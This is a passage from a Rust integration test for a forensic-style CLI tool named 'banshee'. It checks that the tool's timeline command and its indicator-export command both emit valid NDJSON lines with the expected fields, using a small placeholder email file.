        "From: a@example.com\r\nTo: b@example.com\r\nSubject: s\r\nDate: Fri, 16 Oct 2026 09:12:44 +0000\r\n\r\nbody\r\n",
    )
    .expect("write eml");
    let tl_out = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["timeline", "--format", "jsonl"])
        .arg(&eml_path)
        .output()
        .expect("run timeline jsonl");
    assert!(
        tl_out.status.success(),
        "{}",
        String::from_utf8_lossy(&tl_out.stderr)
    );
    let tl_lines: Vec<&str> = std::str::from_utf8(&tl_out.stdout)
        .expect("utf8")
        .lines()
        .collect();
    assert!(tl_lines.len() >= 2, "{:?}", tl_lines);
    for line in tl_lines {
        let obj: serde_json::Value = serde_json::from_str(line).expect("valid ndjson line");
        assert!(obj["time"].is_string());
        assert!(obj["event"].is_string());
    }

    // 5) `export --format jsonl` streams valid NDJSON observables.
    let exp_jsonl = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["export"])
        .arg(&beh_ind_path)
        .args(["--format", "jsonl"])
        .output()
        .expect("export jsonl");
    assert!(
        exp_jsonl.status.success(),
        "{}",
        String::from_utf8_lossy(&exp_jsonl.stderr)
    );
    let exp_lines: Vec<&str> = std::str::from_utf8(&exp_jsonl.stdout)
        .expect("utf8")
        .lines()
        .collect();
    assert!(!exp_lines.is_empty(), "{:?}", exp_lines);
    for line in exp_lines {
        let obj: serde_json::Value = serde_json::from_str(line).expect("valid ioc ndjson");
        assert!(obj["kind"].is_string());
        assert!(obj["value"].is_string());
        assert!(obj["defanged"].is_string());
    }

    std::fs::remove_dir_all(directory).expect("cleanup");
}
